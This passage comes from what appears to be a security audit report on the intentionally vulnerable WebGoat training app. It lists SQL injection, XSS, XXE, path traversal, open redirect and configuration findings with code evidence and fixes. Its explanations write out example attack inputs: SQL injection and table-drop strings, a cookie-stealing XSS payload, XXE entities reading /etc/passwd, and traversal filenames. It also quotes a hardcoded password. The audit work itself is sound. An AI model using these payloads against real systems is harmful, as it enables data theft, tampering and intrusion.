- **Explanation**: Passwords are hashed with a single fast SHA-256 digest instead of a memory-hard KDF (bcrypt/Argon2/PBKDF2). The salt is static and predictable (shared across all users, short), so attackers who obtain the hash values can precompute/rainbow-table or brute-force at billions of guesses per second, recovering weak passwords. Additionally, the resulting `userHash` is stored on a display object exposed to admins (line 25), leaking a password-verifier value — an offline cracking oracle for other users' credentials.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Broken access control – user creation endpoint lacks authorization
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-84`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
```
- **Explanation**: The `addUser` endpoint accepts an arbitrary `User` object from the request body and persists it without any authentication/authorization check — unlike `usersFixed`, which verifies `currentUser.isAdmin()`. Any authenticated (or, depending on global security config, even unauthenticated) user can POST a JSON body to `/access-control/users` or `/access-control/users-admin-fix` and create a user, e.g. with the `admin` flag set, escalating privileges and bypassing the admin-only restriction enforced on the read endpoint. The client-supplied `User` is bound directly to the entity (mass assignment), so the attacker controls all fields including role/admin attributes.

### [LOW] Hardcoded password salt used to render user credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: A static, source-controlled salt constant (`PASSWORD_SALT_SIMPLE` / `PASSWORD_SALT_ADMIN`) is applied to all users and exposed via the user-listing endpoints. Since the salt is identical for every user and publicly readable in the repository, any password hashing based on it is trivially precomputed/rainbow-tabled, weakening credential storage for all accounts.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect via unvalidated `url` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The user-supplied `url` parameter is concatenated directly into the Spring `redirect:` view name with no validation against an allowlist. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` that redirects victims to an attacker-controlled site, enabling phishing campaigns that appear to originate from the trusted application domain.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal via user-controlled `fullName` in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39-44`
- **CWE**: CWE-22
- **Evidence**:
```java
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The `fullName` request parameter is passed unsanitized into `execute()` (in `ProfileUploadBase`), which uses it to construct the destination path for the uploaded file under the WebGoat home directory. An attacker can supply a value containing `../` sequences (e.g., `../../../../../etc/passwd`-adjacent paths or overwriting arbitrary files writable by the server process) to write uploaded content outside the intended profile directory. Since the endpoint accepts any content type (`consumes = ALL_VALUE`) and performs no validation of `fullName` at the controller layer, this enables arbitrary file write/overwrite on the server, potentially leading to remote code execution (e.g., overwriting configuration or startup files).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in file upload via `fullName`
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is attacker-controlled and is used directly as the target filename without any canonicalization or validation. A request with `fullName=../../../../../etc/passwd` (or `..\..\windows\...` on Windows) causes `new File(uploadDirectory, fullName)` to resolve outside the intended per-user upload directory, allowing arbitrary file write/overwrite with the uploaded bytes anywhere the application process can write. The `attemptWasMade`/`solvedIt` checks only influence the lesson feedback — the file write at lines 51–53 happens before any check, so the traversal write succeeds regardless. Impact: arbitrary file creation/overwrite, potentially leading to remote code execution (e.g., overwriting config files, cron jobs, or webapp files).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization (blacklist bypass)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only mitigation against path traversal is removing the literal string `"../"` from the user-supplied `fullName` parameter. This blacklist filter is trivially bypassable: input such as `....//....//etc/` collapses to `../../etc/` after the single-pass `replace`, and `..\` (backslash) or URL-encoded variants are not handled at all. An attacker can therefore supply a filename containing traversal sequences that, when passed to the base class's file-write logic, writes arbitrary files outside the intended upload directory (e.g., overwriting configuration or executing code depending on the sink). The impact is arbitrary file write/read on the server filesystem. A robust fix requires canonicalizing the path and validating that the resolved path remains within the intended base directory (allowlist), rather than stripping known traversal tokens.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path Traversal via URL-encoded input bypassing blacklist
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The filter inspects the raw query string, but `request.getParameter("id")` returns the URL-decoded value. An attacker can send `id=%2e%2e%2f%2e%2e%2fpath-traversal-secret` (or use `..%5c` backslash, or absolute paths like `id=C%3A%2F...` on Windows) so the encoded string contains neither `..` nor `/`, while the decoded value resolves outside `catPicturesDirectory`. The resulting `File` is then read and returned to the attacker (`FileCopyUtils.copyToByteArray`), allowing arbitrary file read on the server (e.g., retrieving `path-traversal-secret.jpg` from the parent directory, or any readable file with a `.jpg`-suffixed path via `../..`). The blacklist approach is also fragile because it doesn't normalize the path before use; a canonicalize-then-compare check against the base directory is required.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip — arbitrary file write via unvalidated ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name is used directly to construct the destination path without validating it against path traversal. An attacker uploads a crafted ZIP containing an entry named e.g. `../../../../../../etc/passwd` (or on Windows `..\..\webgoat.bat`, or a startup script/cron file). `new File(tmpZipDirectory, entryName)` resolves `..` segments, so `Files.copy` writes attacker-controlled content to arbitrary filesystem locations outside the temp directory, with `REPLACE_EXISTING` overwriting existing files. This can lead to remote code execution (e.g., overwriting configuration, cron jobs, or startup scripts) or full file overwrite/destruction. The fix is to canonicalize the destination and verify it starts with the extraction directory, or reject entries containing `..` or absolute paths.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [LOW] Reflected exception message discloses internal decoding details
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-209
- **Evidence**:
```java
  } catch (Exception e) {
    // for providing some instructive guidance, we won't return 4xx error here
    return failed(this).output(e.getMessage()).build();
  }
```
- **Explanation**: An attacker can send an arbitrary `spoof_auth` cookie value to `/SpoofCookie/login`; any exception thrown by `EncDec.decode` has its raw message reflected back in the response. Depending on the encoder implementation, this can leak internal details (e.g., crypto algorithm names, padding errors, stack-derived messages) useful for crafting a forged cookie for user `tom`, which is exactly the goal of the cookie-based authentication bypass in `cookieLoginFlow` (lines 87–103), where a validly encoded cookie for `tom` grants success without any password check.

Note: this is an intentionally vulnerable WebGoat lesson; the cookie-authentication bypass itself (trusting an attacker-forgeable cookie as identity, no signature/MAC) is the designed vulnerability of the exercise rather than an accidental flaw.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Cookie value protected only by reversible encoding, no cryptographic integrity
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-29`
- **CWE**: CWE-327
- **Evidence**:
```
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The "encoding" is just lowercase + a fixed salt string + string reversal + hex + Base64 — all fully reversible transformations with no keyed MAC or encryption. An attacker who obtains one legitimate cookie value can decode it offline (Base64 → hex → reverse), learn the salt by inspecting the trailing 10 characters, and forge arbitrary cookie values (e.g., impersonate another user) that pass `decode()` validation. The salt is not a secret key: it is embedded in every token and recoverable from a single sample, so the scheme provides no integrity or authenticity guarantee.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL statement and executed via `Statement.executeQuery()`. An attacker can supply a payload such as `Smith' union select userid,user_name,password,cookie,cookie,cookie,userid from user_system_data --` to bypass the `last_name` filter, extract arbitrary data from other tables (e.g., password hashes/credentials in `user_system_data`), or alter query logic. The `unionQueryChecker` only detects UNION usage for lesson-scoring purposes and does not sanitize or block anything. The fix is to use a `PreparedStatement` with a bound parameter. Note: this is intentional in the WebGoat training application, but the code as written is a genuinely exploitable SQL injection endpoint.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-controlled `action_string` request parameter is concatenated directly into the SQL query and executed with a `Statement`. An attacker can inject arbitrary SQL (e.g., `%' UNION SELECT ... --` to exfiltrate data, or `'; DROP TABLE access_log; --` to destroy the table, which this lesson's success condition actually rewards). Impact includes data exfiltration and modification/destruction of the database contents. A `PreparedStatement` with a bound parameter should be used instead.

### [LOW] Reflected XSS via unescaped exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79-82`
- **CWE**: CWE-79
- **Evidence**:
```
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: The raw `SQLException` message (which can echo attacker-supplied input from the injected query, depending on the database) and exception messages from the outer catch (line 91) are returned unescaped in the response output. If the database error message reflects the injected payload, an attacker can craft input whose error text contains HTML/JavaScript, which is then rendered in the victim's browser, enabling reflected XSS. Exception messages should be escaped or logged server-side rather than reflected.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via concatenated user input in PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although a `PreparedStatement` is used, only `login_count` is bound as a parameter. The `userid` request parameter (`accountName`) is concatenated directly into the query string, so an attacker can inject arbitrary SQL, e.g. `userid = 1 OR 1=1` or a `UNION SELECT` to extract arbitrary data from the database (and potentially stacked queries depending on the driver). The attacker fully controls the query text after `userid=`, defeating the purpose of the prepared statement and exposing all `user_data` contents.

### [MEDIUM] Reflected XSS via unescaped user input in error/success output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:61`
- **CWE**: CWE-79
- **Evidence**:
```java
"Could not parse: "
    + login_count
    + " to a number"
    + "<br> Your query was: "
    + queryString.replace("?", login_count))
```
- **Explanation**: The raw `login_count` (and, via `queryString`, `accountName`) values are returned verbatim in the response `output`, which is rendered as HTML (`<br>` tags are embedded). A crafted request such as `login_count=<img src=x onerror=alert(document.cookie)>` is reflected unescaped into the page, allowing an attacker to execute script in the context of the WebGoat session (session hijacking, CSRF-style actions).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection in user-supplied query parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: `name` and `auth_tan` come directly from the HTTP request (`@RequestParam`) and are concatenated into the SQL query without parameterization. An attacker can submit e.g. `name=' OR 1=1 --` to bypass authentication and dump all employee records, or use UNION/stacked payloads to extract arbitrary data from the database. Even though this is an intentionally vulnerable lesson endpoint, it is a live, exploitable SQL injection reachable via `POST /SqlInjection/attack8`.

### [HIGH] SQL Injection in logging function
- **File**: `src/main/java/org/owasp/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```java
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

try {
    Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
    statement.executeUpdate(logQuery);
```
- **CWE**: CWE-89
- **Explanation**: The `log()` method builds the INSERT statement by string concatenation. The only mitigation is `action.replace('\'', '"')`, which is trivially bypassable: an attacker can inject a double quote to break out of the string literal (e.g. `name = x", "y`) or use `;` to attempt stacked statements (depending on the JDBC driver, e.g. H2/HSQLDB allow statement stacking), enabling modification or destruction of the `access_log` table or other data. The `time` value is attacker-independent, but `action` derives from user input.

### [MEDIUM] Reflected XSS via database values and exception messages rendered as raw HTML
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:66,89,95,118`
- **CWE**: CWE-79
- **Evidence**:
```java
output.append(generateTable(results));
...
table.append("<td>" + results.getString(i) + "</td>");
...
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: Query results and raw `SQLException` messages are concatenated into HTML without encoding and returned in the `AttackResult` output, which the client renders. An attacker who can control stored data (e.g. via the SQL injection above inserting `<script>...</script>` into employee fields) or who can trigger a SQLException whose message contains attacker-controlled input (many JDBC drivers echo the offending query/values in the error message) achieves stored/reflected XSS in the session of any user viewing the lesson output.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement executed at line 65. An attacker can break out of the string literal and append arbitrary SQL (e.g., `name = ' OR 1=1 -- ` or a stacked/`UPDATE` payload such as `'; UPDATE employees SET salary = 999999 WHERE auth_tan = '3SL99A' -- `), since the statement runs with `execute()` on a live connection. Impact: full manipulation of the `employees` table (integrity violation demonstrated by the lesson logic itself) and data exposure. Even though this is an intentionally vulnerable lesson endpoint, the injection is real and exploitable by any authenticated user hitting `POST /SqlInjection/attack9`. Fix: use a `PreparedStatement` with bound parameters.

### [LOW] Reflected XSS via raw SQLException message in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:86-88`
- **CWE**: CWE-79
- **Evidence**:
```
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: The exception message, which can echo back attacker-controlled input from the injected query (e.g., invalid SQL containing HTML/JavaScript), is returned unencoded in the response output and rendered in the browser. An attacker can craft a payload whose SQL error message contains script markup, leading to reflected XSS when the result is displayed. Fix: HTML-encode the message before including it in output.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure deserialization of untrusted XML via XStream
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The user-supplied `payload` request parameter is deserialized directly with a default-configured XStream instance. XStream without security framework restrictions (no `XStream.addPermission`/`denyTypes` setup) allows arbitrary type instantiation via crafted XML (e.g., dynamic proxy / `EventHandler` gadget chains as in CVE-2013-7285), leading to remote code execution. The string replacements (removing `+`, `\r`, `\n`, etc.) are trivially bypassed and provide no security. An attacker can POST a malicious XML payload to `/VulnerableComponents/attack1` to execute arbitrary code on the server.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unencoded user input in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The attacker-controlled request parameter `field1` is concatenated directly into an HTML string and returned in the response `output` without any HTML encoding or output escaping. The only check is the `XSS_PATTERN` regex, which merely detects (and rejects) a specific `<script>alert(...)</script>` shape on `field2` and accepts it on `field1` — it is not a sanitizer. An attacker can inject arbitrary markup/JavaScript (e.g., `<img src=x onerror=...>` or any payload not matching the narrow regex) into a crafted link; a victim clicking it executes the script in the context of the WebGoat session, enabling session hijacking or actions on behalf of the victim. (Note: this is an intentionally vulnerable lesson endpoint, but it constitutes a real reflected XSS in the running application.)

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The user-supplied request body `commentStr` is passed directly to `comments.parseXml(commentStr, false)`. The `false` argument (in contrast to the "simple"/safe parsing mode used elsewhere in this lesson package) indicates the XML parser is configured with DTDs and external entities enabled. An attacker can submit a comment containing a DTD with an external entity, e.g. `<!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///home/webgoat/XXE/<user>/secret.txt">]>` or an external entity pointing to an attacker-controlled URL (WebWolf), causing the server to read arbitrary local files (including the per-user `secret.txt` created at line 61) or perform SSRF. The file contents are reflected back through the comment text (line 80–83) or exfiltrated out-of-band, disclosing sensitive data from the server. This is the intentionally vulnerable lesson endpoint, but as shipped it is a real, exploitable XXE/SSRF flaw reachable by any authenticated user.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection — external DTD/schema protections disabled by default
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
protected Comment parseXml(String xml, boolean securityEnabled)
    throws XMLStreamException, JAXBException {
  var jc = JAXBContext.newInstance(Comment.class);
  var xif = XMLInputFactory.newInstance();

  // TODO fix me disabled for now.
  if (securityEnabled) {
    xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
    xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
  }

  var xsr = xif.createXMLStreamReader(new StringReader(xml));

  var unmarshaller = jc.createUnmarshaller();
  return (Comment) unmarshaller.unmarshal(xsr);
}
```
- **Explanation**: The `XMLInputFactory` is created with default settings, and the only hardening (disabling external DTDs and external schema resolution) is applied only when the caller passes `securityEnabled == true`. When called with `false` (the "disabled for now" path per the TODO), attacker-supplied XML is parsed with external entity resolution enabled. An attacker who can control the `xml` string can submit a document containing a malicious DTD, e.g. `<!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` with `&xxe;` in the text content, to read local files from the server, or use `http://` entities for SSRF. If the parsed result is echoed back to the user (as comments typically are), the file contents are disclosed directly (out-of-band or in-band data exfiltration). The fix is to unconditionally set `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA` to `""` and additionally disable DTD support entirely (`xif.setProperty(XMLInputFactory.SUPPORT_DTD, false)`), rather than gating it behind a flag.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:58-61`
- **CWE**: CWE-611
- **Evidence**:
```
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts attacker-controlled XML in the request body and parses it with external entity processing enabled (the `false` flag passed to `parseXml` disables secure processing, allowing DTDs/external entities). An attacker can submit a payload such as `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>` to read arbitrary local files, perform SSRF against internal services, or cause denial of service via entity expansion ("billion laughs"). The parsed content is reflected back through the comments list, enabling out-of-band and in-band exfiltration.

### [LOW] Verbose Exception Stack Trace Returned to Client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```
String error = ExceptionUtils.getStackTrace(e);
attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: Full internal exception stack traces (including file paths, library versions, and parser error details) are returned in the HTTP response. This aids attackers in fingerprinting the server and refining XXE/file-read payloads (e.g., confirming whether a file exists via parser error differences).

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an arbitrary, attacker-controlled XML string (`@RequestBody String commentStr`) and parses it with external entities enabled (the `false` flag disables secure/disabled-entity processing, as confirmed by the lesson's own sample DTD at lines 83–88 that references `file:` entities and exfiltrates contents via an HTTP request). An attacker can POST a crafted XML document with a DTD such as `<!ENTITY xxe SYSTEM "file:///etc/passwd">` to read local files from the server, or use `http://` entities to perform SSRF. The file contents are reflected back through the stored comment (`comments.addComment`), enabling direct exfiltration. Impact: local file disclosure and SSRF on the application server.

### [LOW] Verbatim exception stack trace returned in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60-62`
- **CWE**: CWE-209
- **Evidence**:
```
error = ExceptionUtils.getStackTrace(e);
...
return failed(this).output(error).build();
```
- **Explanation**: Full internal exception stack traces (including file system paths, library versions, and details of failed entity resolution) are returned directly to the client in the HTTP response, aiding attackers in fingerprinting the server and refining XXE/file-read payloads.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload via attacker-controlled filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled (the multipart filename header) and is used unvalidated in `Path.resolve()`. A filename like `../../../../etc/passwd` or `../../../webapps/app/shell.jsp` escapes the per-user directory, allowing an authenticated user to write arbitrary files anywhere the process has permissions (and to delete arbitrary files via `Files.deleteIfExists`). This can lead to remote code execution, e.g. overwriting configuration files or dropping files into web-served directories. The path should be normalized and verified to remain within `destinationDir` (e.g. using `destinationFile.normalize().startsWith(destinationDir.toPath())`), and the filename should be stripped of path components.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the entire application. State-changing endpoints such as `POST /files` and `/requests` (which are also `permitAll`) can be invoked cross-site against an authenticated victim's session, allowing an attacker to upload files or submit requests on the victim's behalf.

### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-261 (Improper Encoding of Password / CWE-916)
- **Evidence**:
```
public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing; passwords are stored and compared in plaintext. Any database read access (SQL injection, backup leak) directly exposes user credentials, and the same password is reused across WebGoat/WebWolf.

### [MEDIUM] Unauthenticated file upload and file access endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Anyone can upload files via unauthenticated `POST /files` and retrieve any served file via unauthenticated `GET /files/**` and `/fileupload/**`. This turns the server into an open file host (abuse for malware/phishing hosting) and, combined with the password-reset endpoint being public, may allow attackers to read other users' uploaded files or password-reset artifacts.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Sensitive Actuator endpoints exposed (env, configprops)
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: Exposing `env` and `configprops` over the web discloses the full application configuration, including datasource URLs, OAuth client secrets, keystore passwords, and any environment variables. Unless Spring Boot Security blocks `/actuator/**` (not shown here), an unauthenticated attacker can retrieve credentials and configuration details, enabling further attacks against the application and its database.

### [MEDIUM] Stack traces disclosed to clients on errors
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: With `include-stacktrace=always`, every error response returns full Java stack traces to any client, including unauthenticated users. This leaks internal class names, library versions, file paths, and potentially sensitive values from exception messages, aiding attackers in fingerprinting the stack and identifying exploitable components.

### [LOW] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password defaults to the well-known value `password` and the keystore is bundled in the classpath (`classpath:goatkeystore.pkcs12`). Anyone with the JAR can extract the private key. When TLS is enabled (`WEBGOAT_SSLENABLED=true`) without overriding the env var, the deployment uses a publicly known private key, enabling impersonation/MITM.

### [LOW] TLS disabled by default
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: HTTPS is off unless explicitly enabled, so sessions, credentials, and lesson data are transmitted in cleartext by default, allowing network attackers to intercept or hijack sessions.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [LOW] Hardcoded credentials in client-side code
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for user `Jerry` is hardcoded in JavaScript shipped to the browser. Anyone can view the page source and obtain valid credentials, allowing authentication as that user. Credentials must never be embedded in client-side code; use a server-side session-based login flow instead.

### [MEDIUM] JWT tokens stored in localStorage susceptible to XSS token theft
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
